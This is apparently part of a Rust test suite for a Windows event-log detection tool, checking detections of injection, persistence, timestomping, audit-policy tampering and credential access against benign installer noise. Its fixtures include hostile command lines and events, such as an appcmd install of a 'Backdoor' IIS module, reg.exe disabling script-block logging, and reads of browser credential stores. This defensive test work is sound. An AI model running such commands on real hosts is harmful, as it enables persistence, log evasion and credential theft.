            events: vec![(SYSMON, SYSMON_CHANNEL, 7, vec![("Image", "C:\\Windows\\System32\\inetsrv\\InetMgr.exe"), ("ImageLoaded", "C:\\Users\\a\\AppData\\Local\\Temp\\evil.dll"), ("Signed", "false")])],
        },
    ]
}

#[test]
fn host_event_labeled_cases_keep_routine_noise_below_the_alert_threshold() -> Result<(), String> {
    let mut score = Score::default();
    let mut misses = Vec::new();
    for case in host_cases() {
        let dir = temp_dir(case.name)?;
        let path = dir.join(format!("{}.xml", case.name));
        let events: Vec<HostEvent> = case.events.clone();
        fs::write(&path, host_body(&events)).map_err(|e| e.to_string())?;
        let report = analyze_path(&path);
        let _ = fs::remove_dir_all(&dir);
        let report = report?;
        let hit = flagged(&report) || alerted(&report);
        score.record(case.label, hit);
        if hit != (case.label == Label::Attack) {
            misses.push(format!(
                "{} -> verdict={:?} confirmed_attacks={} {:?}",
                case.name,
                report.verdict,
                report.invariant_defense.confirmed_attack_count,
                report
                    .findings
                    .iter()
                    .map(|f| format!("{}:{:?}:{}", f.rule_id, f.severity, f.event_or_status))
                    .collect::<Vec<_>>()
            ));
        }
    }
    eprintln!(
        "host labeled score: {score:?} precision={:.3} recall={:.3}",
        score.precision(),
        score.recall()
    );
    assert!(misses.is_empty(), "misclassified: {misses:?}");
    Ok(())
}

#[test]
fn benign_installer_and_security_components_do_not_mask_real_techniques() -> Result<(), String> {
    const SYSMON: &str = "Microsoft-Windows-Sysmon";
    const CHANNEL: &str = "Microsoft-Windows-Sysmon/Operational";
    const INJECTION: &str = "WIN-PROC-INJECT-012";
    const PERSIST: &str = "WIN-SYSMON-PERSIST-009";
    const AMSI: &str = "WIN-AMSI-ETW-BYPASS-020";
    const TIMESTOMP: &str = "WIN-ANTIFORENSICS-USN-023";
    const INTEGRATOR: &str =
        "C:\\Program Files (x86)\\Microsoft Office\\root\\integration\\integrator.exe";
    const UNTRUSTED_INTEGRATOR: &str = "C:\\Users\\a\\AppData\\Local\\Temp\\integrator.exe";
    const POLICY: &str = "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging";
    const TARGET: &str = "C:\\Users\\a\\AppData\\Local\\Temp\\target.exe";
    const OFFICE_KEY: &str = "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\outlook.exe\\MitigationOptions";
    const DEBUGGER_KEY: &str = "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\arbitrary.exe\\Debugger";
    let check = |name: &str,
                 events: Vec<(u32, Vec<(&'static str, &'static str)>)>,
                 rules: &[(&str, bool)]|
     -> Result<(), String> {
        let dir = temp_dir(name)?;
        let path = dir.join(format!("{name}.xml"));
        let events = events
            .into_iter()
            .map(|(id, fields)| (SYSMON, CHANNEL, id, fields))
            .collect::<Vec<_>>();
        fs::write(&path, host_body(&events)).map_err(|e| e.to_string())?;
        let report = analyze_path(&path);
        let _ = fs::remove_dir_all(&dir);
        let report = report?;
        for (rule, expected) in rules {
            assert_eq!(
                report.findings.iter().any(|f| f.rule_id == *rule),
                *expected,
                "{name}: {rule}: {:?}",
                report.findings
            );
        }
        Ok(())
    };
    let defender =
        "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.2111.5-0\\MsMpEng.exe";
    let thread = |source: &'static str| {
        vec![
            ("SourceImage", source),
            (
                "TargetImage",
                "C:\\Users\\a\\AppData\\Local\\Temp\\setup.exe",
            ),
            ("StartModule", "C:\\Windows\\System32\\KERNEL32.DLL"),
        ]
    };
    check(
        "defender-remote-thread",
        vec![(8, thread(defender))],
        &[(INJECTION, false)],
    )?;
    check(
        "same-named-user-defender-remote-thread",
        vec![(8, thread("C:\\Users\\a\\AppData\\Local\\Temp\\MsMpEng.exe"))],
        &[(INJECTION, true)],
    )?;
    let tamper = |image: &'static str, kind: &'static str| vec![("Image", image), ("Type", kind)];
    check("unknown-locked-process", vec![(25, tamper("<unknown process>", "Image is locked for access"))], &[(INJECTION, false)])?;
    check("unknown-replaced-process", vec![(25, tamper("<unknown process>", "Image is replaced"))], &[(INJECTION, true)])?;
    check("known-locked-process", vec![(25, tamper("C:\\Windows\\System32\\conhost.exe", "Image is locked for access"))], &[(INJECTION, true)])?;
    let runtime = "C:\\Windows\\Temp\\{102A4D01-CA2D-44B9-AC01-60CFB742CC2D}\\.be\\windowsdesktop-runtime-5.0.13-win-x64.exe";
    let runonce = "HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\RunOnce";
    let registry = |image: &'static str, target: &'static str, details: &'static str| vec![("Image", image), ("TargetObject", target), ("Details", details), ("EventType", "SetValue")];
    check("runtime-runonce", vec![(12, registry(runtime, runonce, "")), (13, registry(runtime, runonce, "C:\\Windows\\Temp\\runtime.exe"))], &[(PERSIST, false)])?;
    check("runtime-runonce-shell", vec![(13, registry(runtime, runonce, "powershell.exe"))], &[(PERSIST, true)])?;
    check("untrusted-runonce", vec![(13, registry("C:\\Users\\a\\AppData\\Local\\Temp\\evil.exe", runonce, ""))], &[(PERSIST, true)])?;
    check("runtime-run-key", vec![(13, registry(runtime, "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", ""))], &[(PERSIST, true)])?;
    let timestamp = |process: &'static str, target: &'static str| vec![("Image", process), ("TargetFilename", target), ("CreationUtcTime", "2022-02-08 11:46:10"), ("PreviousCreationUtcTime", "2021-01-01 00:00:00")];
    let npp_process = "C:\\Users\\user\\AppData\\Local\\Temp\\462282~1\\target.exe";
    let npp_xml = "C:\\Users\\user\\AppData\\Local\\Temp\\nsnBFDB.tmp\\nppLocalization\\afrikaans.xml";
    const LOGKILL: &str = "WIN-EVASION-LOGKILL-TIMESTOMP-001";
    check("notepad-localization-timestamps", vec![(2, timestamp(npp_process, npp_xml))], &[(TIMESTOMP, false), (LOGKILL, false)])?;
    check("notepad-process-other-target", vec![(2, timestamp(npp_process, "C:\\Users\\user\\AppData\\Local\\Temp\\evil.exe"))], &[(TIMESTOMP, true), (LOGKILL, true)])?;
    check("script-host-notepad-target", vec![(2, timestamp("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", npp_xml))], &[(TIMESTOMP, true), (LOGKILL, true)])?;
    let ifeo = |process: &'static str, target: &'static str| {
        vec![
            ("Image", process),
            ("TargetObject", target),
            ("EventType", "SetValue"),
        ]
    };
    check(
        "office-integrator-mitigation",
        vec![(13, ifeo(INTEGRATOR, OFFICE_KEY))],
        &[(PERSIST, false)],
    )?;
    for office in ["scanost.exe", "scanpst.exe"] {
        let key = if office == "scanost.exe" { "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\scanost.exe\\MitigationOptions" } else { "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\scanpst.exe\\MitigationOptions" };
        check("office-integrator-scan-mitigation", vec![(13, ifeo(INTEGRATOR, key))], &[(PERSIST, false)])?;
    }
    check("office-integrator-scan-key", vec![(12, ifeo(INTEGRATOR, "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\scanost.exe"))], &[(PERSIST, false)])?;
    check("office-integrator-scan-debugger", vec![(13, ifeo(INTEGRATOR, "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\scanost.exe\\Debugger"))], &[(PERSIST, true)])?;
    check(
        "same-named-user-integrator-mitigation",
        vec![(13, ifeo(UNTRUSTED_INTEGRATOR, OFFICE_KEY))],
        &[(PERSIST, true)],
    )?;
    check(
        "trusted-office-integrator-arbitrary-debugger",
        vec![(13, ifeo(INTEGRATOR, DEBUGGER_KEY))],
        &[(PERSIST, true)],
    )?;
    let policy = |event: &'static str, value: &'static str, writer: &'static str| {
        vec![
            ("Image", writer),
            ("TargetObject", POLICY),
            ("EventType", event),
            ("Details", value),
        ]
    };
    check(
        "policy-enable-script-block-logging",
        vec![(
            13,
            policy(
                "SetValue",
                "DWORD (0x00000001)",
                "C:\\Windows\\System32\\mmc.exe",
            ),
        )],
        &[(AMSI, false)],
    )?;
    check(
        "policy-delete-script-block-logging-by-service",
        vec![(
            12,
            policy("DeleteValue", "", "C:\\Windows\\System32\\svchost.exe"),
        )],
        &[(AMSI, false)],
    )?;
    check(
        "policy-disable-script-block-logging",
        vec![(
            13,
            policy(
                "SetValue",
                "DWORD (0x00000000)",
                "C:\\Windows\\System32\\reg.exe",
            ),
        )],
        &[(AMSI, true)],
    )?;
    check(
        "policy-delete-script-block-logging-by-reg",
        vec![(
            12,
            policy("DeleteValue", "", "C:\\Windows\\System32\\reg.exe"),
        )],
        &[(AMSI, true)],
    )?;
    let process = |description: &'static str| {
        vec![
            ("Image", TARGET),
            ("ProcessId", "6868"),
            ("Description", description),
        ]
    };
    let timestamp = |target: &'static str| {
        vec![
            ("Image", TARGET),
            ("ProcessId", "6868"),
            ("TargetFilename", target),
        ]
    };
    let package = "C:\\Program Files (x86)\\Notepad++\\autoCompletion\\actionscript.xml";
    let protected = "C:\\Windows\\System32\\drivers\\etc\\hosts";
    check(
        "generic-target-exe-known-installer-package",
        vec![(1, process("Notepad++ Installer")), (2, timestamp(package))],
        &[(TIMESTOMP, false)],
    )?;
    check(
        "generic-target-exe-known-installer-protected",
        vec![
            (1, process("Notepad++ Installer")),
            (2, timestamp(protected)),
        ],
        &[(TIMESTOMP, true)],
    )?;
    check(
        "generic-target-exe-unknown-package",
        vec![(1, process("Unknown")), (2, timestamp(package))],
        &[(TIMESTOMP, true)],
    )?;
    Ok(())
}

#[test]
fn unsigned_installer_runtime_only_exempts_same_directory_microsoft_assemblies() -> Result<(), String> {
    const SYSMON: &str = "Microsoft-Windows-Sysmon";
    const CHANNEL: &str = "Microsoft-Windows-Sysmon/Operational";
    const RULE: &str = "WIN-SYS-MODULE-032";
    let setup = "C:\\Users\\a\\AppData\\Local\\Temp\\7zS123\\x64\\SetupFrontEnd.exe";
    let module = "C:\\Users\\a\\AppData\\Local\\Temp\\7zS123\\x64\\System.Private.Xml.dll";
    for (name, image, target, company, status, expected) in [
        ("unsigned-runtime", setup, module, "Microsoft Corporation", "Unavailable", false),
        ("invalid-runtime", setup, module, "Microsoft Corporation", "Invalid", true),
        ("different-publisher", setup, module, "Unknown", "Unavailable", true),
        ("different-directory", setup, "C:\\Users\\a\\AppData\\Local\\Temp\\evil\\System.Private.Xml.dll", "Microsoft Corporation", "Unavailable", true),
    ] {
        let dir = temp_dir(name)?;
        let path = dir.join(format!("{name}.xml"));
        let events = [
            (SYSMON, CHANNEL, 11, vec![("Image", setup), ("TargetFilename", target)]),
            (SYSMON, CHANNEL, 7, vec![("Image", image), ("ImageLoaded", target), ("Signed", "false"), ("SignatureStatus", status), ("Company", company)]),
        ];
        fs::write(&path, host_body(&events)).map_err(|e| e.to_string())?;
        let report = analyze_path(&path);
        let _ = fs::remove_dir_all(&dir);
        let report = report?;
        assert_eq!(report.findings.iter().any(|f| f.rule_id == RULE), expected, "{name}: {:?}", report.findings);
    }
    Ok(())
}

#[test]
fn iis_setup_and_detection_signature_files_do_not_mask_real_tools() -> Result<(), String> {
    const SYSMON: &str = "Microsoft-Windows-Sysmon";
    const CHANNEL: &str = "Microsoft-Windows-Sysmon/Operational";
    const IIS: &str = "WEB-IIS-NATIVE-MODULE-001";
    const IIS_EXT: &str = "WEB-IIS-MODULE-BACKDOOR-001";
    const POTATO: &str = "WIN-POTATO-PRIVESC-001";
    const SIGMA_POTATO: &str = "SIGMA-WIN-POTATO-015";
    const CRED: &str = "WIN-SYS-CRED-028";
    let check = |name: &str, id: u32, fields: Vec<(&'static str, &'static str)>, rules: &[(&str, bool)]| -> Result<(), String> {
        let dir = temp_dir(name)?;
        let path = dir.join(format!("{name}.xml"));
        fs::write(&path, host_body(&[(SYSMON, CHANNEL, id, fields)])).map_err(|e| e.to_string())?;
        let report = analyze_path(&path);
        let _ = fs::remove_dir_all(&dir);
        let report = report?;
        for (rule, expected) in rules {
            assert_eq!(report.findings.iter().any(|f| f.rule_id == *rule), *expected, "{name}: {rule}: {:?}", report.findings);
        }
        Ok(())
    };
    let iis = |process: &'static str, parent: &'static str, command: &'static str| vec![
        ("Image", process), ("ParentImage", parent), ("CommandLine", command),
    ];
    let setup = "C:\\Windows\\System32\\inetsrv\\iissetup.exe";
    let appcmd = "C:\\Windows\\System32\\inetsrv\\appcmd.exe";
    let native = "C:\\Windows\\System32\\inetsrv\\appcmd.exe install module -name:HttpLoggingModule -image:C:\\Windows\\System32\\inetsrv\\loghttp.dll -lock:true";
    let hostile = "C:\\Windows\\System32\\inetsrv\\appcmd.exe install module -name:Backdoor -image:C:\\Users\\a\\AppData\\Local\\Temp\\evil.dll";
    check("iis-built-in-module-setup", 1, iis(setup, "C:\\Windows\\System32\\services.exe", native), &[(IIS, false), (IIS_EXT, false)])?;
    check("iis-built-in-module-child", 1, iis(appcmd, setup, native), &[(IIS, false), (IIS_EXT, false)])?;
    check("iis-untrusted-module-child", 1, iis(appcmd, "C:\\Windows\\System32\\cmd.exe", hostile), &[(IIS, true), (IIS_EXT, true)])?;
    check("iis-setup-user-module", 1, iis(setup, "C:\\Windows\\System32\\services.exe", hostile), &[(IIS, true), (IIS_EXT, true)])?;
    check("iis-console-child-of-setup", 1, vec![
        ("Image", "C:\\Windows\\System32\\conhost.exe"),
        ("ParentImage", setup),
        ("ParentCommandLine", native),
        ("CommandLine", "C:\\Windows\\System32\\conhost.exe 0xffffffff -ForceV1"),
    ], &[(IIS, false), (IIS_EXT, false)])?;
    let artifact = |target: &'static str| vec![("Image", "C:\\Windows\\Explorer.exe"), ("TargetFilename", target)];
    check("potato-signature-artifact", 11, artifact("C:\\tools\\signatures\\sigma-rules\\pipe_created_efspotato_namedpipe.yml"), &[(POTATO, false), (SIGMA_POTATO, false)])?;
    check("potato-tool-artifact", 11, artifact("C:\\Users\\a\\AppData\\Local\\Temp\\rottenpotato.exe"), &[(POTATO, true)])?;
    check("potato-sigma-tool-artifact", 11, artifact("C:\\Users\\a\\AppData\\Local\\Temp\\efspotato.exe"), &[(SIGMA_POTATO, true)])?;
    check("mimikatz-signature-artifact", 11, artifact("C:\\tools\\signatures\\sigma-rules\\win_alert_mimikatz_keywords.yml"), &[(CRED, false)])?;
    check("mimikatz-tool-artifact", 11, artifact("C:\\Users\\a\\AppData\\Local\\Temp\\mimikatz.exe"), &[(CRED, true)])?;
    Ok(())
}

#[test]
fn unsigned_dependency_from_own_installed_vendor_only_exempts_unavailable_signature() -> Result<(), String> {
    const SYSMON: &str = "Microsoft-Windows-Sysmon";
    const CHANNEL: &str = "Microsoft-Windows-Sysmon/Operational";
    const RULE: &str = "WIN-SYS-MODULE-032";
    let process = "C:\\Program Files (x86)\\Pidgin\\pidgin.exe";
    let module = "C:\\Program Files (x86)\\Pidgin\\Gtk\\bin\\libpangoft2-1.0-0.dll";
    for (name, target, status, expected) in [
        ("pidgin-own-dependency", module, "Unavailable", false),
        ("pidgin-invalid-dependency", module, "Invalid", true),
        ("pidgin-other-vendor", "C:\\Program Files (x86)\\Other\\libpangoft2-1.0-0.dll", "Unavailable", true),
    ] {
        let dir = temp_dir(name)?;
        let path = dir.join(format!("{name}.xml"));
        let events = [
            (SYSMON, CHANNEL, 11, vec![("Image", "C:\\Windows\\System32\\msiexec.exe"), ("TargetFilename", target)]),
            (SYSMON, CHANNEL, 7, vec![("Image", process), ("ImageLoaded", target), ("Signed", "false"), ("SignatureStatus", status), ("Company", "Red Hat Software")]),
        ];
        fs::write(&path, host_body(&events)).map_err(|e| e.to_string())?;
        let report = analyze_path(&path);
        let _ = fs::remove_dir_all(&dir);
        let report = report?;
        assert_eq!(report.findings.iter().any(|f| f.rule_id == RULE), expected, "{name}: {:?}", report.findings);
    }
    Ok(())
}

fn audit_policy_report(name: &str, events: &[(u32, &str, &str, &str)]) -> Result<OnPremAnalysisReport, String> {
    let dir = temp_dir(name)?;
    let path = dir.join(format!("{name}.xml"));
    let mut body = String::from("<Events>");
    for (second, category, change, actor) in events {
        let sid = if *actor == "SYSTEM" { "S-1-5-18" } else { "S-1-5-21-1001" };
        body.push_str(&event_xml("Microsoft-Windows-Security-Auditing", "Security", 4719, *second,
            &[("SubjectUserSid", sid), ("SubjectUserName", actor), ("SubcategoryId", category), ("AuditPolicyChanges", change)]));
    }
    body.push_str("</Events>");
    fs::write(&path, body).map_err(|e| e.to_string())?;
    let report = analyze_path(&path);
    let _ = fs::remove_dir_all(&dir);
    report
}

#[test]
fn observation_json_routes_positive_and_incomplete_evidence_without_leaking_details() -> Result<(), String> {
    let dir = temp_dir("observation-json")?;
    let input = dir.join("private-audit.xml");
    let raw_path = dir.join("restricted.json");
    let observation_path = dir.join("observation.json");
    let body = event_xml(
        "Microsoft-Windows-Security-Auditing", "Security", 4719, 0,
        &[("SubjectUserSid", "S-1-5-21-1001"), ("SubjectUserName", "sensitive-test-account"),
            ("SubcategoryId", "%%12544"), ("AuditPolicyChanges", "%%8448")],
    );
    fs::write(&input, format!("<Events>{body}</Events>")).map_err(|e| e.to_string())?;
    let result = fdai_log_win::run_cli(&[
        "analyze".into(), input.display().to_string(), "--quiet".into(),
        "--require-channel".into(), "missing.example.test=Security".into(),
        "--report-json".into(), raw_path.display().to_string(),
        "--report-observation-json".into(), observation_path.display().to_string(),
    ])
    .and_then(|()| {
        let raw = fs::read_to_string(&raw_path).map_err(|e| e.to_string())?;
        let observation = fs::read_to_string(&observation_path).map_err(|e| e.to_string())?;
        Ok((raw, observation))
    });
    fs::remove_dir_all(&dir).map_err(|e| e.to_string())?;
    let (raw, observation) = result?;
    assert!(raw.contains("sensitive-test-account"));
    assert!(raw.contains("missing.example.test"));
    assert!(!observation.contains("sensitive-test-account"));
    assert!(!observation.contains("missing.example.test"));
    assert!(!observation.contains("private-audit.xml"));
    let doc: serde_json::Value = serde_json::from_str(&observation).map_err(|e| e.to_string())?;
    assert_eq!(doc["schema"], "fdai.log_win_observation.v1");
    assert_eq!(doc["assessment"], "high_risk_indicators");
    assert_eq!(doc["confirmation"], "not_independently_verified");
    assert_eq!(doc["evidence_sufficiency"], "insufficient");
    assert_eq!(doc["security_review"], true);
    assert_eq!(doc["collection_review"], true);
    assert_eq!(doc["finding_counts"]["critical"], 1);
    Ok(())
}

#[test]
fn endpoint_artifact_names_do_not_prove_commands_or_database_audit_activity() -> Result<(), String> {
    let dir = temp_dir("artifact-names")?;
    let input = dir.join("mixed.xml");
    let body = [
        sysmon_event(11, 0, &[
            ("Image", r"C:\Windows\explorer.exe"),
            ("TargetFilename", r"C:\Reference\mimikatz_xp_cmdshell_uselogoncredential_appinit_dlls_rtcore64.yml"),
        ]),
        sysmon_event(13, 1, &[
            ("Image", r"C:\Windows\System32\poqexec.exe"),
            ("TargetObject", r"HKLM\COMPONENTS\Windows\ntdsutil\Version"),
        ]),
        sysmon_event(1, 2, &[("Image", r"C:\Tools\mimikatz.exe")]),
        event_xml("MSSQL$INSTANCE", "Application", 33205, 3, &[
            ("statement", "xp_cmdshell"), ("succeeded", "false"),
        ]),
        sysmon_event(6, 4, &[("ImageLoaded", r"C:\Staging\rtcore64.sys")]),
        sysmon_event(13, 5, &[
            ("TargetObject", r"HKLM\System\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential"),
            ("Details", "DWORD (0x00000001)"),
        ]),
        sysmon_event(10, 6, &[
            ("SourceImage", r"C:\Tools\inventory.exe"),
            ("TargetImage", r"C:\Windows\System32\lsass.exe"),
            ("GrantedAccess", "0x1410"),
        ]),
        sysmon_event(11, 7, &[
            ("Image", r"C:\Windows\explorer.exe"),
            ("TargetFilename", r"C:\Reference\lockbit_caddywiper.yml"),
        ]),
        sysmon_event(1, 8, &[
            ("Image", r"C:\Windows\notepad.exe"),
            ("CommandLine", r"notepad.exe C:\Reference\blackcat.yml"),
        ]),
        event_xml("Example-Provider", "Application", 4688, 9, &[
            ("NewProcessName", r"C:\Test\weaxor.exe"),
        ]),
        sysmon_event(1, 10, &[("Image", r"C:\Test\lockbit.exe")]),
        sysmon_event(11, 11, &[
            ("Image", r"C:\Program Files\Browser\browser.exe"),
            ("TargetFilename", r"C:\Users\Example\AppData\Local\Google\Chrome\User Data\Default\Login Data"),
        ]),
        event_xml("Microsoft-Windows-Security-Auditing", "Security", 4663, 12, &[
            ("ProcessName", r"C:\Test\reader.exe"),
            ("ObjectType", "File"),
            ("ObjectName", r"C:\Users\Example\AppData\Roaming\Browser\key4.db"),
            ("AccessMask", "0x1"),
        ]),
        sysmon_event(11, 13, &[
            ("Image", r"C:\Windows\explorer.exe"),
            ("TargetFilename", r"C:\Reference\frpc-rtcore64.sys.yml"),
        ]),
        sysmon_event(3, 14, &[
            ("Image", r"C:\Test\frpc.exe"),
            ("DestinationIp", "203.0.113.10"),
            ("DestinationPort", "443"),
        ]),
    ].concat();
    fs::write(&input, format!("<Events>{body}</Events>")).map_err(|e| e.to_string())?;
    let report = analyze_path(&input);
    fs::remove_dir_all(&dir).map_err(|e| e.to_string())?;
    let report = report?;
    for (rule, expected_events) in [
        ("AD-CRED-DUMP-010", &[1, 10][..]),
        ("DB-MSSQL-XPCMDSHELL-002", &[33205][..]),
        ("RANSOM-PRE-DEFENDER-TAMPER-001", &[6][..]),
        ("WIN-LSA-WDIGEST-014", &[13][..]),
        ("WIN-ADV-PERSIST-015", &[][..]),
        ("WIN-RANSOM-WIPER-MBR-001", &[1][..]),
        ("SIGMA-EDR-STEALER-018", &[4663][..]),
        ("NET-TUNNEL-EXFIL-EXT-001", &[3][..]),
        ("WIN-BYOVD-PPL-BYPASS-001", &[6][..]),
    ] {
        let event_ids: Vec<_> = report.findings.iter().filter(|f| f.rule_id == rule)
            .filter_map(|f| f.sample_evidence.as_ref()?.event_id)
            .collect();
        assert_eq!(event_ids, expected_events, "{rule}");
    }
    assert!(report.findings.iter().any(|f| f.rule_id == "AD-CRED-DUMP-010"
        && f.severity == Severity::High && f.event_or_status.starts_with("Sysmon 10")));
    assert!(report.findings.iter().any(|f| f.rule_id == "WIN-RANSOM-WIPER-MBR-001"
        && f.severity == Severity::High));
    Ok(())
}

#[test]
fn single_system_audit_policy_removal_is_critical_but_atomic_reapply_is_silent() -> Result<(), String> {
    let single = audit_policy_report("audit-single", &[(0, "%%12544", "%%8448", "SYSTEM")])?;
    assert!(single.anti_forensics_detected);
    assert_eq!(single.verdict, BreachVerdict::HighRiskIndicators);
    assert!(single.findings.iter().any(|f| f.rule_id == "WIN-LOG-CLEAR-001" && f.severity == fdai_log_win::model::Severity::Critical));
    let human = audit_policy_report("audit-human", &[(0, "%%12544", "%%8448", "alice")])?;
    assert!(human.anti_forensics_detected);
    assert!(human.findings.iter().any(|f| f.rule_id == "WIN-LOG-CLEAR-001" && f.severity == fdai_log_win::model::Severity::Critical));
    let reapply = audit_policy_report("audit-reapply", &[(0, "%%12544", "%%8448", "SYSTEM"), (2, "%%12544", "%%8449", "SYSTEM")])?;
    assert!(!reapply.anti_forensics_detected);
    assert!(!reapply.findings.iter().any(|f| f.rule_id == "WIN-LOG-CLEAR-001"));
    Ok(())
}

#[test]
fn isolated_system_audit_policy_removals_remain_critical_outside_a_bulk_window() -> Result<(), String> {
    let four = audit_policy_report("audit-four", &[(0, "%%12544", "%%8448", "SYSTEM"), (1, "%%12545", "%%8448", "SYSTEM"), (2, "%%12546", "%%8448", "SYSTEM"), (3, "%%12548", "%%8448", "SYSTEM")])?;
    assert!(four.anti_forensics_detected);
    assert!(four.findings.iter().filter(|f| f.rule_id == "WIN-LOG-CLEAR-001").all(|f| f.severity == fdai_log_win::model::Severity::Critical));
    let duplicate = audit_policy_report("audit-duplicate", &[(0, "%%12544", "%%8448", "SYSTEM"), (1, "%%12544", "%%8448", "SYSTEM"), (2, "%%12544", "%%8448", "SYSTEM"), (3, "%%12544", "%%8448", "SYSTEM"), (4, "%%12544", "%%8448", "SYSTEM")])?;
    assert!(duplicate.anti_forensics_detected);
    let separated = audit_policy_report("audit-separated", &[(0, "%%12544", "%%8448", "SYSTEM"), (1, "%%12545", "%%8448", "SYSTEM"), (2, "%%12546", "%%8448", "SYSTEM"), (3, "%%12548", "%%8448", "SYSTEM"), (4, "%%13568", "%%8448", "SYSTEM"), (30, "%%13569", "%%8448", "SYSTEM")])?;
    assert!(separated.anti_forensics_detected);
    assert!(separated.findings.iter().any(|f| f.rule_id == "WIN-LOG-CLEAR-001" && f.severity == fdai_log_win::model::Severity::Low));
    assert!(separated.findings.iter().any(|f| f.rule_id == "WIN-LOG-CLEAR-001" && f.severity == fdai_log_win::model::Severity::Critical));
    Ok(())
}

/// A system-initiated audit policy reset touches many subcategories in one second; it is reported
/// once per host so a single event cannot bury the findings that matter.
#[test]
fn bulk_system_audit_policy_reset_is_reported_once_per_host() -> Result<(), String> {
    const SEC: &str = "Microsoft-Windows-Security-Auditing";
    let subcategories = ["%%12544", "%%12545", "%%12546", "%%12548", "%%13568", "%%13569"];
    let events: Vec<HostEvent> = subcategories
        .iter()
        .map(|sub| {
            (
                SEC,
                "Security",
                4719u32,
                vec![
                    ("SubjectUserSid", "S-1-5-18"),
                    ("SubjectUserName", "WS01$"),
                    ("SubjectDomainName", "WORKGROUP"),
                    ("SubcategoryId", *sub),
                    ("AuditPolicyChanges", "%%8448"),
                ],
            )
        })
        .collect();
    let dir = temp_dir("audit-reset")?;
    let path = dir.join("audit-reset.xml");
    fs::write(&path, host_body(&events)).map_err(|e| e.to_string())?;
    let report = analyze_path(&path);
    let _ = fs::remove_dir_all(&dir);
    let report = report?;
    let resets: Vec<_> = report
        .findings
        .iter()
        .filter(|f| f.rule_id == "WIN-LOG-CLEAR-001")
        .collect();
    assert_eq!(resets.len(), 1, "expected one consolidated finding: {resets:?}");
    assert!(
        resets[0].evidence_summary_en.contains('6'),
        "summary should carry the subcategory count: {}",
        resets[0].evidence_summary_en
    );
    assert!(!alerted(&report), "a system policy reset alone is a review item, not a compromise verdict");
    Ok(())
}
